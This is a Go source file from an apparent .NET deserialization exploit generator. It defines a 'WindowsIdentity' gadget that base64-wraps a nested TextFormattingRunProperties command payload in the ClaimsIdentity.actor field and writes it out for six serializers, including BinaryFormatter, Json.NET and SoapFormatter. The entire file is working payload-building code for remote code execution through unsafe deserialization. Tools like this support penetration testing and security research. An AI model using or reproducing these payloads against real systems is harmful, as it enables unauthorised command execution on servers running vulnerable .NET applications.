package gadget

import (
	"encoding/base64"
	"fmt"

	"g0serial/internal/escape"
	"g0serial/internal/model"
	"g0serial/internal/nrbf"
	"g0serial/internal/spec"
)

func init() { Register(&WindowsIdentity{}) }

const (
	wiAQN   = "System.Security.Principal.WindowsIdentity, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
	wiField = "System.Security.ClaimsIdentity.actor"
)

// actor
type WindowsIdentity struct{}

func (*WindowsIdentity) Name() string { return "WindowsIdentity" }

func (*WindowsIdentity) SupportedFormatters() []string {
	return []string{
		spec.FormatterBinaryFormatter,
		spec.FormatterLosFormatter,
		spec.FormatterJsonNet,
		spec.FormatterDataContract,
		spec.FormatterNetDataContractSerializer,
		spec.FormatterSoapFormatter,
	}
}

func (g *WindowsIdentity) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	inner, err := innerBF("TextFormattingRunProperties", cmd, opts)
	if err != nil {
		return nil, err
	}
	b64 := base64.StdEncoding.EncodeToString(inner)

	switch formatter {
	case spec.FormatterBinaryFormatter, spec.FormatterLosFormatter:
		w := nrbf.NewRaw()
		w.Header()
		w.SystemClassWithMembersAndTypes(1, "System.Security.Principal.WindowsIdentity",
			[]string{wiField}, []byte{1}, [][]byte{nil})
		w.String(5, b64)
		return w.Bytes(), nil

	case spec.FormatterJsonNet:
		t := `{
                    '$type': '` + wiAQN + `',
                    '` + wiField + `': '` + escape.JSONSingleQuoted(b64) + `'
                }`
		if opts.UseSimpleType {
			t = replaceAll(t, wiAQN, model.ParseTypeRef(wiAQN).AQN(true))
		}
		return renderRaw(t, opts, false), nil

	case spec.FormatterDataContract:
		t := `<root type="` + wiAQN + `">
    <WindowsIdentity xmlns:i="http://www.w3.org/2001/XMLSchema-instance" xmlns:x="http://www.w3.org/2001/XMLSchema" xmlns="http://schemas.datacontract.org/2004/07/System.Security.Principal">
      <` + wiField + ` i:type="x:string" xmlns="""">` + b64 + `</` + wiField + `>
       </WindowsIdentity>
</root>
`
		return renderRaw(t, opts, true), nil

	case spec.FormatterNetDataContractSerializer:
		t := `<root>
<w xmlns:i="http://www.w3.org/2001/XMLSchema-instance" z:Type="System.Security.Principal.WindowsIdentity" z:Assembly="mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089" xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/" xmlns="""">
  <` + wiField + ` z:Type="System.String" z:Assembly="0" >` + b64 + `</` + wiField + `>
</w>
</root>
`
		return renderRaw(t, opts, true), nil

	case spec.FormatterSoapFormatter:
		body := fmt.Sprintf(`<a1:WindowsIdentity id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/System.Security.Principal/mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089">
      <System.Security.ClaimsIdentity.actor xsi:type="xsd:string" xmlns="""">%s</System.Security.ClaimsIdentity.actor>
    </a1:WindowsIdentity>`, b64)
		payload := fmt.Sprintf(soapEnvelope, body)
		return renderRaw(payload, opts, true), nil

	default:
		return nil, fmt.Errorf("WindowsIdentity does not support formatter %q", formatter)
	}
}
